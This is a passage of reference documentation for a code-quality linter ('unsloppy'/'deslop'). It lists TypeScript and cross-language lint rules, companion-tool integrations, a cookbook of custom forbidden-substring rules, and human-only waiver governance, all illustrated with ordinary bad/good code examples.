- **How to fix:** Fix the underlying error, or write `// @ts-expect-error -- <reason >= 12 chars>` or `// eslint-disable-next-line <rule> -- <reason >= 12 chars>`.

##### `TS_HARDCODED_FALLBACK_SECRET`
- **Severity:** `error` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** Environment secret/token lookup falls back to a hardcoded default string (`|| "..."` or `?? "..."`).
- **Why it matters:** If the environment variable is unset in production, the server silently authenticates or signs tokens using a publicly known fallback string.
- **How to fix:** Fail closed at startup when required secret environment variables are missing instead of providing a hardcoded fallback.

###### Example (`TS_TYPE_LAUNDERING`)

```ts
// Bad: double-cast bypasses TypeScript checking without validating runtime shape
export function decodeUser(raw: unknown): User {
  return raw as unknown as User;
}

// Good: validate at runtime with a type guard (or document an external invariant with // SAFETY:)
export function decodeUser(raw: unknown): User {
  if (typeof raw !== "object" || raw === null || !("id" in raw)) {
    throw new TypeError("Invalid user payload: missing string 'id'");
  }
  return raw as User;
}
```

---

#### 2.4.2 Async, Error Handling & Runtime Pitfalls (6)

##### `TS_EMPTY_CATCH`
- **Severity:** `error` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** `catch` block swallows an exception silently with an empty `{}` body.
- **Why it matters:** Empty `catch` blocks hide network failures, corrupt JSON payloads, and permission errors behind apparent success.
- **How to fix:** Log, rethrow with context, or explicitly return a typed error result.

##### `TS_CONSOLE_IN_PROD`
- **Severity:** `warning` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** Leftover `console.log` or `console.debug` statement in production TypeScript code.
- **Why it matters:** Ad-hoc console logs pollute structured server output, leak debug internals, and slow hot UI loops.
- **How to fix:** Remove temporary `console.log`/`console.debug` calls or route diagnostic events through your structured logger.

##### `TS_JSON_DEEP_CLONE`
- **Severity:** `warning` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** Uses `JSON.parse(JSON.stringify(...))` as a cloning shortcut.
- **Why it matters:** JSON round-tripping corrupts `Date`, `Map`, `Set`, `undefined`, and `BigInt` values while wasting allocation and CPU.
- **How to fix:** Use built-in `structuredClone(value)` or construct explicit typed copies.

##### `TS_SORT_NO_COMPARATOR`
- **Severity:** `warning` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** Calls `.sort()` without an explicit comparator function.
- **Why it matters:** JavaScript `Array.prototype.sort()` converts items to UTF-16 strings by default (`[10, 2].sort()` produces `[10, 2]`) and mutates the array in place.
- **How to fix:** Pass a comparator (`items.toSorted((a, b) => a - b)` or `items.slice().sort((a, b) => a - b)` on older runtimes).

##### `TS_ASYNC_NO_AWAIT`
- **Severity:** `warning` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** `async` function contains zero `await` expressions.
- **Why it matters:** Unnecessary `async` wrappers turn synchronous errors into rejected promises and hide synchronous control flow.
- **How to fix:** Remove `async` if the function does no asynchronous work, or await the async operation cleanly.

##### `TS_VOIDED_PROMISE`
- **Severity:** `warning` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** Uses `void someCall(...)` to fire-and-forget a call without `.catch(...)` error handling.
- **Why it matters:** Dropped promises cause unhandled rejections and silently abandon failed background work.
- **How to fix:** `await` the call or attach `.catch((err) => ...)` to record or handle failures explicitly.

###### Examples (`TS_ASYNC_NO_AWAIT` & `TS_VOIDED_PROMISE`)

```ts
// Bad: `async` wraps a synchronous constant and `void` drops rejections silently
export async function apiVersion(): Promise<string> {
  return "1.0.0";
}

export function refreshInBackground(): void {
  void syncState();
}

// Good: drop unnecessary `async`, and handle promise rejection on background work
export function apiVersion(): string {
  return "1.0.0";
}

export function refreshInBackground(onError: (err: unknown) => void): void {
  void syncState().catch(onError);
}
```

---

#### 2.4.3 Module Layer Architecture (1)

##### `TS_ARCH_BOUNDARY`
- **Severity:** `error` · **Language:** `typescript` · **Layer:** `D0-static`
- **Summary:** TypeScript module imports a higher layer defined in `ts_layer_order` of `deslop.toml`.
- **Why it matters:** Upward imports across application layers introduce cycles and tangle core domain code with UI/framework shells.
- **How to fix:** Invert the dependency with callbacks/interfaces in the lower layer, or move shared types into a lower layer listed earlier in `ts_layer_order`.

###### Example (`TS_ARCH_BOUNDARY`)

```toml
# unsloppy.toml / deslop.toml
ts_layer_order = ["domain", "services", "ui"]
```

```ts
// Bad: src/domain/model.ts imports upward from `ui`
import { WidgetProps } from "../ui/Widget";

// Good: ui imports from domain (downward edge matching ts_layer_order)
import type { DomainItem } from "../domain/model";
```

---

### 2.5 `WIRE_*` — Cross-Language Backend/Frontend Contract Rules (4)

Configure `wire_dto_types` and `wire_client_dirs` in `unsloppy.toml` / `deslop.toml` to enforce end-to-end backend/frontend parity:

##### `WIRE_EXHAUSTIVE_DESTRUCTURE`
- **Severity:** `error` · **Language:** `cross-wire` · **Layer:** `D0-static`
- **Summary:** Protocol data-transfer object (DTO) struct destructuring uses wildcard `..`, silently dropping fields across layers.
- **Why it matters:** When a protocol message gains a field, `..` ignores it without a compiler error, causing mismatched defaults between producer and consumer.
- **How to fix:** Destructure every field of DTO types listed in `wire_dto_types` in `deslop.toml` explicitly without `..`.

##### `WIRE_STRINGLY_JSON_SCRAPE`
- **Severity:** `warning` · **Language:** `cross-wire` · **Layer:** `D0-static`
- **Summary:** Application handler scrapes dynamic JSON via repeated `.get("key").and_then(...)` lookups instead of typed schemas.
- **Why it matters:** Raw string-keyed JSON extraction bypasses compile-time protocol parity and hides renamed or missing fields.
- **How to fix:** Decode wire payloads into a shared typed contract struct rather than poking raw string keys repeatedly.

##### `WIRE_RAW_RPC_CALL`
- **Severity:** `error` · **Language:** `cross-wire` · **Layer:** `D0-static`
- **Summary:** Frontend code calls `fetch("/api/...")` outside the configured typed transport client directory.
- **Why it matters:** Ad-hoc `fetch` calls bypass shared request/response types, auth headers, and error normalization.
- **How to fix:** Route backend API calls through your typed client module inside a directory listed in `wire_client_dirs` in `deslop.toml`.

##### `WIRE_ORPHAN_EVENT_TOPIC`
- **Severity:** `warning` · **Language:** `cross-wire` · **Layer:** `D0-static`
- **Summary:** Frontend subscribes to a custom backend event topic that is never emitted in backend code.
- **Why it matters:** Dead or renamed event subscriptions leave UI panels silently stale with no runtime or compiler error.
- **How to fix:** Verify the exact topic name matches the backend emitter, or remove the stale listener.

###### Examples (`WIRE_*`)

```toml
# unsloppy.toml / deslop.toml
wire_dto_types = ["SessionEvent"]
wire_client_dirs = ["web/api"]
```

```rust
// Bad (WIRE_EXHAUSTIVE_DESTRUCTURE): `..` hides newly added DTO fields at compile time
let SessionEvent { id, .. } = event;

// Good: every DTO field must be explicitly acknowledged
let SessionEvent { id, seq, kind } = event;
```

```ts
// Bad (WIRE_RAW_RPC_CALL + WIRE_ORPHAN_EVENT_TOPIC) inside web/ui/panel.ts:
fetch("/api/turns"); // bypasses typed transport client in web/api/
source.addEventListener("turn_finished", onTurn); // backend only emits "turn_completed"

// Good: call typed client in web/api/client.ts and match exact backend topic
import { getTurns } from "../api/client";
source.addEventListener("turn_completed", onTurn);
```

---

## 3. Complete Companion Rule Reference

During `unsloppy check` (and `unsloppy gate`), `unsloppy` runs installed companion collectors in parallel (`crates/core-runner/src/companion_findings.rs`) and merges their diagnostics into the unified `Finding` stream (respecting `disabled_rules`, `exclude_dirs`, `--lang`, `--changed`, and `(rule_id, file, line)` deduplication). Set `UNSLOPPY_SKIP_EXTERNAL_FINDINGS=1` to run pure native `D0` only.

### 3.1 `DESLOP_PLEASE_*` (`deslop-please` v0.3.0+)

Executed when a supported manifest exists (`Cargo.toml`, `go.mod`/`go.work`, `package.json`/`tsconfig.json`/`jsconfig.json`, `pyproject.toml`, `Package.swift`, `pom.xml`, `build.gradle*`, `CMakeLists.txt`, `meson.build`, etc.). All 7 structural lints plus stale-allowlist tracking map directly from `crates/core-runner/src/companion_deslop_please.rs`:

| Normalized Rule ID | Underlying Lint | Layer | Severity | What it detects & How to fix |
|---|---|---|---|---|
| `DESLOP_PLEASE_MODULE_CYCLE` | `module-cycle` | `BuildD1` | `warning` | Cyclic module imports coupling layers together. Break the cycle by extracting shared types or helpers into a lower leaf module. |
| `DESLOP_PLEASE_TANGLE` | `tangle` | `BuildD1` | `warning` | Densely coupled module cluster with bidirectional dependencies acting as a hidden monolith. Untangle into a one-way DAG with a narrow facade or leaf contract module. |
| `DESLOP_PLEASE_FIELD_LEAK` | `field-leak` | `BuildD1` | `warning` | Internal struct fields exposed across module boundaries. Make leaked fields private and expose behavior through narrow methods. |
| `DESLOP_PLEASE_SHALLOW_MODULE` | `shallow-module` | `BuildD1` | `warning` | Shallow module exposing too many tiny entry points relative to hidden logic. Merge thin pass-through wrappers into callers or deepen behind a simpler API. |
| `DESLOP_PLEASE_WIDE_DIRECTORY` | `wide-directory` | `BuildD1` | `warning` | Too many sibling files in one flat directory diluting boundaries. Group related files into focused submodules with narrow re-exports. |
| `DESLOP_PLEASE_LONG_FILE` | `long-file` | `BuildD1` | `warning` | Oversized source file mixing unrelated responsibilities. Split unrelated responsibilities into cohesive submodules. |
| `DESLOP_PLEASE_TIME_IN_TEST` | `time-in-test` | `BuildD1` | `warning` | Sleeping or reading wall-clock time in tests. Wait on an explicit condition/channel or inject a deterministic mock clock. |
| `DESLOP_PLEASE_FIXED_ALLOWED` | `fixed_allowed` | `BuildD1` | `warning` | Stale entry in `.deslop-please.allow` that is now fixed. Run `deslop-please --update-allow .deslop-please.allow` to prune resolved entries. |

**Configuration & Allowlist Workflow**:
- **`disabled_rules` mapping**: Any `DESLOP_PLEASE_<LINT>` entry in `disabled_rules` (`unsloppy.toml`) is automatically forwarded as `--ignore <lint>` to `deslop-please` in both `check` and `gate` (note: `DESLOP_PLEASE_FIXED_ALLOWED` is a synthetic check on `fixed_allowed`, not a CLI `--ignore` lint).
- **Rust cfg flags**: `rust_feature_selection` (`--all-features`, `--no-default-features`, `--features ...`) and `rust_target` (`--target ...`) from `unsloppy.toml` are automatically forwarded to `deslop-please`.
- **`.deslop-please.allow` workflow**: If `.deslop-please.allow` exists at the repository root, `unsloppy` passes `--allow .deslop-please.allow`. Record accepted legacy structural items with `deslop-please --update-allow .deslop-please.allow`; once those items are refactored, `DESLOP_PLEASE_FIXED_ALLOWED` reminds you to re-run `--update-allow` so resolved debt cannot silently return.

---

### 3.2 `DESLOPFY_*` (`cargo-deslopfy` v0.5.0+)

Runs `cargo deslopfy --format json` (adding `--changed-since HEAD` when `--changed` is active) inside Cargo workspaces that have `Cargo.lock`, `deslopfy.toml`, or `deslopfy-baseline.toml` (`crates/core-runner/src/companion_findings.rs`):

| Rule ID | Layer | Severity | Meaning & Remediation |
|---|---|---|---|
| `DESLOPFY_<RULE_CODE>` | `BuildD1` | from tool (`error`/`warning`) | Every diagnostic from `cargo-deslopfy`'s `findings`/`diagnostics`/`issues` arrays normalized with `DESLOPFY_` prefix (e.g. `DESLOPFY_SWALLOWED_ERROR`, `DESLOPFY_REDUNDANT_CLONE`). Preserves native file, line, message, rationale, and fix. |
| `DESLOPFY_STALE_BASELINE` | `BuildD1` | `warning` | Emitted for entries in `stale_baseline` whose count dropped (`baseline N -> now M`). Run `cargo deslopfy baseline` to regenerate `deslopfy-baseline.toml` and lock in the improvement. |
| `DESLOPFY_DISABLED_CORE` | `BuildD1` | `warning` | Emitted for entries in `disabled_core` disabled inside `deslopfy.toml` (surfacing any recorded `reason`). Re-enable the core rule or record a scoped waiver. |
| `DESLOPFY_FILE_ERROR` | `BuildD1` | `warning` | Emitted when `cargo-deslopfy` fails to parse or analyze a `.rs` file (`files[].error`). Fix syntax or I/O issues so the file is analyzed. |

**`deslopfy.toml` & `deslopfy-baseline.toml` Ratchet Workflow**:
- Keep rule settings in `deslopfy.toml` (avoid disabling core rules without cause, or `DESLOPFY_DISABLED_CORE` will surface them).
- Track legacy counts in `deslopfy-baseline.toml`; whenever fixes lower counts, `DESLOPFY_STALE_BASELINE` prompts you to regenerate `deslopfy-baseline.toml` via `cargo deslopfy baseline` so counts move strictly downward.

---

### 3.3 `ANTISLOP_*` (`anti-slop` v4.1+)

Ingests Mode 2 audit reports and UI direction guardrails (`crates/core-runner/src/companion_antislop.rs`):

| Rule ID | Layer | Severity | Trigger & Remediation |
|---|---|---|---|
| `ANTISLOP_R_01` .. `ANTISLOP_R_40` | `AiAuditA1` | `error` or `warning` | Unresolved `R-01..R-40` items parsed from the latest `anti-slop/audit-*.md` report. Lines marked `- [x]`, `* [x]`, `[fixed]`, `[resolved]`, `(fixed)`, `(resolved)`, `| pass |`, `: pass`, or `~~strikethrough~~` are skipped. Items tagged `[HIGH]`, `HIGH:`, `HARD GATE`, `[FAIL]`, `| FAIL`, or `FAIL |` map to `error`; others map to `warning`. `R-25` includes WCAG AA contrast guidance (`contrast-check.py`), `R-32`/`R-34` cover `:focus-visible` and keyboard navigation. |
| `ANTISLOP_R_37` | `AiAuditA1` | `warning` | Automatically emitted when a UI/web project (detected via `next.config.*`, `vite.config.*`, `astro.config.*`, `svelte.config.*`, `nuxt.config.*`, `tailwind.config.*`, `index.html`, or React/Next/Vue/Svelte/Astro/Solid/Tailwind in `package.json`) lacks `DESIGN.md`, `design.md`, or `docs/DESIGN.md`. |
| `ANTISLOP_DELIVERY_GATE` | `AiAuditA1` | `error` | Emitted when the latest `anti-slop/audit-*.md` report contains a failing `Delivery Gate` line (`FAIL`). |
| `ANTISLOP_AUDIT_READ_ERROR` | `AiAuditA1` | `warning` | Emitted when `anti-slop/` or its latest `audit-*.md` file cannot be listed or read due to filesystem permissions/I/O errors. |

---

### 3.4 `TOKENSAVE_*` (`tokensave`)

When `.tokensave/` and `tokensave` exist, `unsloppy` invokes `tokensave quality-diff`, `tokensave verify --json`, and `tokensave status --json` (`crates/core-runner/src/companion_tokensave.rs`):

| Rule ID | Layer | Severity | Meaning & Remediation |
|---|---|---|---|
| `TOKENSAVE_<CODE>` | `StaticD0` | from tool | New or worsened structural regressions reported by `tokensave quality-diff --base <base> --target HEAD --json`. |
| `TOKENSAVE_INCOMPLETE_DIFF` | `StaticD0` | `warning` | `tokensave quality-diff` returned `complete: false`. Run `tokensave sync` on base and target branches. |
| `TOKENSAVE_INDEX_INTEGRITY` | `StaticD0` | `error` | `tokensave verify --json` reported `ok: false` or `errors`/`issues` > 0. Rebuild via `tokensave sync --force`. |
| `TOKENSAVE_STALE_INDEX` | `StaticD0` | `warning` | `tokensave verify --json` reported `stale_files`, `modified_files`, `missing_files`, or `unindexed_files` (up to 10 entries). Run `tokensave sync`. |
| `TOKENSAVE_CIRCULAR_DEPS` | `StaticD0` | `warning` | `tokensave status --json` reported circular dependency edges (`> 0`). Inspect with `tokensave_circular` / `tokensave_dsm`. |
| `TOKENSAVE_DEAD_CODE` | `StaticD0` | `warning` | `tokensave status --json` reported unreachable/dead symbols (`> 0`). Prune via `tokensave_dead_code`. |
| `TOKENSAVE_LOW_HEALTH` | `StaticD0` | `warning` | Composite `health_score` `< 6000` (out of `10000`). Inspect hotspots via `tokensave_health` and `tokensave_dsm`. |
| `TOKENSAVE_EMPTY_INDEX` | `StaticD0` | `warning` | Source files exist in the workspace, but `tokensave status --json` reports `0` indexed files. Run `tokensave sync --force`. |

---

### 3.5 Rust Ecosystem & Deep Companions (`CARGO_*`, `RUST_ANYTHING_*`, `FAST_ANYTHING_*`)

Collected automatically from cached state files under `.unsloppy/` (or `.deslop/`) or `mutants.out/missed.txt`, and executed live when `UNSLOPPY_DEEP_FINDINGS=1` (`crates/core-runner/src/companion_rust_ecosystem.rs` and `companion_deep_tools.rs`):

| Rule ID | Tool / Source | Layer | Severity | Cached State / Live Command |
|---|---|---|---|---|
| `CARGO_AUDIT_<ADVISORY>` / `CARGO_AUDIT_<KIND>` | `cargo-audit` | `BuildD1` | `error` (vuln) / `warning` (yanked/unmaintained) | `.unsloppy/cargo-audit.json` or `cargo audit --json` |
| `CARGO_VET_UNAUDITED_CRATE` | `cargo-vet` | `BuildD1` | `error` | `.unsloppy/cargo-vet.json` or `cargo vet --locked --output-format json` (when `supply-chain/config.toml` exists) |
| `CARGO_HAKARI_VERIFY_DRIFT` | `cargo-hakari` | `BuildD1` | `warning` | Live `cargo hakari verify` (when `.config/hakari.toml` exists & `UNSLOPPY_DEEP_FINDINGS=1`) |
| `CARGO_GEIGER_UNSAFE_USED` | `cargo-geiger` | `BuildD1` | `warning` | `.unsloppy/cargo-geiger.json` or `cargo geiger --output-format Json` |
| `CARGO_ANNEAL_PROOF_FAILED` | `cargo-anneal` | `RuntimeD2` | `error` | `.unsloppy/cargo-anneal.json` or `cargo anneal verify` (when `anneal.toml` exists) |
| `CARGO_ANNEAL_ASSUMED_OBLIGATION` | `cargo-anneal` | `RuntimeD2` | `warning` | `.unsloppy/cargo-anneal.json` / `cargo anneal verify` (`status == "assumed"`) |
| `CARGO_LLVM_COV_LOW_COVERAGE` | `cargo-llvm-cov` | `RuntimeD2` | `warning` | `.unsloppy/llvm-cov.json` or `cargo llvm-cov --workspace --json --summary-only` (threshold: `rust_min_coverage_lines`, default `80%`) |
| `CARGO_MUTANTS_MISSED_MUTANT` | `cargo-mutants` | `RuntimeD2` | `warning` | `mutants.out/missed.txt` or `.unsloppy/cargo-mutants-missed.txt` |
| `CARGO_CAREFUL_UB_OR_PANIC` | `cargo-careful` | `RuntimeD2` | `error` | `.unsloppy/cargo-careful.log` (detects `unsafe precondition(s) violated`, `misaligned pointer dereference`, `panicked at`) |
| `RUST_ANYTHING_<KIND>` / `RUST_ANYTHING_OBLIGATION_GAP` | `rust-anything` | `RuntimeD2` | `error` | `.unsloppy/rust-anything.json` or `rust-anything obligations . --check` (when `.rust-anything` / `rust-anything.toml` exists) |
| `FAST_ANYTHING_<KIND>` | `fast-anything` | `RuntimeD2` | `error` (`regression`) / `warning` (`hotspot`) | `.unsloppy/fast-anything.json` or `fast-anything context --json` (when `.fast-anything` / `fast-anything.json` exists) |

---

## 4. Custom Rules Cookbook (`[[custom_rules]]`)

Define project-specific forbidden-substring guardrails in `unsloppy.toml` (or legacy `deslop.toml`). Custom rules are parsed in `crates/core-contract/src/custom_rule.rs` with strict validation (`#[serde(deny_unknown_fields)]`) and evaluated on non-comment production lines (`FileScope::Production`, `!is_manifest`) in `crates/core-scanner/src/rules/mod.rs`.

### Schema Reference (`crates/core-contract/src/custom_rule.rs`)

| Field | Type | Required | Validation & Behavior |
|---|---|---|---|
| `id` | `string` | Yes | Trimmed length `>= 4` chars; only uppercase ASCII letters (`A-Z`), digits (`0-9`), and `_` (e.g. `PROJ_NO_RAW_SQL`). |
| `lang` | `string` | No | One of `rust`, `go`, `typescript`, or `agnostic`. Omit (or leave empty) to match files across all languages. |
| `severity` | `string` | No | `"warning"` / `"warn"` (default) or `"error"`. Unknown values fail config loading. |
| `forbid` | `string` | Conditional | Single non-empty exact substring matched against trimmed non-comment production lines. Either `forbid` or `forbid_any` must be non-empty. |
| `forbid_any` | `string[]` | Conditional | List of non-empty exact substrings (deduplicated with `forbid`; empty entries are rejected). |
| `glob` | `string` | No | Relative file glob filter (e.g. `"crates/**/*.rs"`). |
| `exclude_glob` | `string` | No | Single exclusion glob merged into `exclude_globs`. |
| `exclude_globs` | `string[]` | No | List of relative exclusion globs (e.g. `["crates/db/**", "src/migrations/**"]`). |
| `summary` | `string` | Yes | Must be `>= 16` characters. |
| `why` | `string` | Yes | Must be `>= 16` characters explaining the concrete risk. |
| `fix` | `string` | Yes | Must be `>= 16` characters explaining the exact remediation. |

### Cookbook Recipes

#### Recipe 1: Ban Raw SQL String Interpolation (`PROJ_NO_RAW_SQL`)

```toml
[[custom_rules]]
id = "PROJ_NO_RAW_SQL"
lang = "rust"
severity = "error"
forbid = "format!(\"SELECT "
forbid_any = [
  "format!(\"DELETE ",
  "format!(\"UPDATE ",
  "format!(\"INSERT ",
]
glob = "crates/**/*.rs"
exclude_globs = ["crates/migrations/**"]
summary = "Raw SQL string interpolation via format!() detected."
why = "Interpolating values into SQL strings opens SQL injection vulnerabilities and breaks query plan caching."
fix = "Use parameterized bind placeholders (sqlx::query! or rusqlite params![]) instead."
```

#### Recipe 2: Ban Legacy/Deprecated Crate or Helper (`PROJ_NO_LEGACY_TIME`)

```toml
[[custom_rules]]
id = "PROJ_NO_LEGACY_TIME"
lang = "rust"
severity = "error"
forbid_any = ["chrono::Utc::now(", "lazy_static!"]
exclude_glob = "crates/legacy-bridge/**"
summary = "Deprecated chrono::Utc::now or lazy_static! macro used."
why = "Workspace standardized on time/jiff and std::sync::LazyLock to shrink dependency trees and drop proc-macro overhead."
fix = "Replace lazy_static! with std::sync::LazyLock and use the workspace clock service instead."
```

#### Recipe 3: Ban Hardcoded Hex Colors in UI Components (`PROJ_NO_HARDCODED_HEX`)

```toml
[[custom_rules]]
id = "PROJ_NO_HARDCODED_HEX"
lang = "typescript"
severity = "warning"
forbid_any = ["\"#", "'#"]
glob = "src/components/**"
exclude_globs = ["src/components/tokens.ts"]
summary = "Hardcoded hex color literal found inside UI component source."
why = "Inline hex literals bypass DESIGN.md semantic theme tokens and break dark/high-contrast theme parity."
fix = "Reference CSS custom properties or tokens from src/components/tokens.ts instead of raw hex strings."
```

#### Recipe 4: Enforce Structured Telemetry Over Direct `println!` in Services (`PROJ_USE_STRUCTURED_LOGS`)

```toml
[[custom_rules]]
id = "PROJ_USE_STRUCTURED_LOGS"
lang = "go"
severity = "warning"
forbid_any = ["fmt.Print(", "fmt.Printf(", "fmt.Println("]
glob = "internal/service/**"
summary = "Unstructured fmt.Print* output detected inside service package."
why = "Plain stdout prints bypass JSON request correlation IDs and log-level filtering in production."
fix = "Log structured fields through slog.InfoContext(ctx, ...) or the injected logger interface."
```

---

## 5. Disabling Rules, Inline Suppressions & Human-Only Waivers

Choose the narrowest mechanism that fits the invariant:

| Mechanism | Scope | Taints Receipt? | When to Use |
|---|---|---|---|
| **Code fix** | Local | No | Always prefer fixing the root cause first. |
| **`#[expect(lint, reason = "...")]`** | Rust item/block | No | When a specific compiler/Clippy lint has a proven invariant (`>= 12` char non-placeholder `reason`). Compiler warns when stale. |
| **Inline comment waiver** (`// deslop:allow ...`) | Single line + next line | Yes (`waived_count`) | When a single `D0` static finding has a concrete, permanent technical invariant on that exact line. |
| **Project waiver** (`unsloppy waive`) | File or repo, time-bounded | Yes (`waived_count` / `project_waivers`) | Temporary technical debt approved by a human operator with an explicit `expires_on` (`YYYY-MM-DD`) deadline. |
| **`disabled_rules` in `unsloppy.toml`** | Entire workspace | Recorded in config | Project-wide policy opt-out for rules that do not fit the repository's architecture (e.g. a CLI binary opt-out or specific `DESLOP_PLEASE_*` lint). |

### Inline Comment Suppressions

Place an inline comment on the exact finding line or immediately above it (`crates/core-scanner/src/rules/mod.rs`, `predicates.rs`, and `crates/core-ratchet/src/waiver.rs`). Use `// deslop:allow <RULE_ID> reason="..."` (or `# deslop:allow ...` in YAML/shell/Python) as a real line comment (doc comments `///` and `//!` are ignored; `scan_file_lines` triggers on `deslop:allow `, while `parse_inline_waiver_comment` accepts both `deslop:allow ` and `unsloppy:allow `):

```rust
// deslop:allow RUST_CLONE_DENSITY reason="Backtrack parser snapshots require owned token buffers until arena refactor"
let snapshot = tokens.clone();
```

### Project Waivers (`unsloppy waive`, `.unsloppy/waivers.json`)

```bash
unsloppy waive RUST_CLONE_DENSITY \
  --file crates/parser/src/state.rs \
  --expires 2027-06-01 \
  --reason "Parser backtrack snapshots require owned token buffer until arena refactor lands"
```

Manage and audit existing waivers:

```bash
unsloppy waivers list            # list recorded waivers in .unsloppy/waivers.json
unsloppy waivers check           # fail if any waiver is expired, stale, or malformed
```

### Governance, Anti-Trivial Validation & Tainting Rules

- **Minimum justification (`crates/core-ratchet/src/reason.rs`)**: Every waiver `reason`, `#[expect(..., reason = "...")]`, `#[allow(..., reason = "...")]`, and `// SAFETY:` comment must be at least **12 characters** (after trimming quotes and `.`/`!`) and must not use placeholder strings (`ok`, `safe`, `fix`, `todo`, `later`, `temp`, `tmp`, `ignore`, `none`, `wip`, `hack`, `skip`, `na`, `n/a`, `trust me`, `works`, `needed`, `fine`, `test`, `legacy`, `todo:`, `fixme:`, `temporary workaround`, `placeholder`, `document reason`, `fix later`, `remove later`, `will fix`). Violations emit `CORE_TRIVIAL_WAIVER`, `RUST_TRIVIAL_LINT_REASON`, or `RUST_WEAK_SAFETY_COMMENT`.
- **Expiration & staleness (`crates/core-ratchet/src/waiver.rs` & `waiver_codec.rs`)**:
  - `expires_on` uses strict `YYYY-MM-DD` format; once past `today_ymd`, the waiver stops suppressing findings and emits `CORE_EXPIRED_WAIVER` (`error`).
  - Non-expired waivers matching zero findings or targeting a missing/renamed file emit `CORE_STALE_WAIVER` (`warning`).
  - Malformed `.unsloppy/waivers.json` (or `.deslop/waivers.json`) files emit `CORE_INVALID_WAIVER_FILE` (`error`), and invalid individual entries emit `CORE_TRIVIAL_WAIVER` (`error`).
- **Receipt tainting (`crates/core-receipt/src/builder.rs`)**: Active inline or project waivers (`waived_count > 0`), expired waivers (`expired_waivers > 0`), skipped/degraded steps, dirty git working trees, and production `unsafe` blocks mark `VerificationReceipt.tainted = true` with human-readable `taint_reasons` until resolved.
- **Human-only enforcement (`crates/mcp-server/src/tools.rs`)**: Waivers are intentionally **excluded from the MCP server**. `list_tools` omits `unsloppy_waive`, and calling `unsloppy_waive` directly returns `isError: true` instructing the AI agent to ask a human operator to run `unsloppy waive` in the CLI.
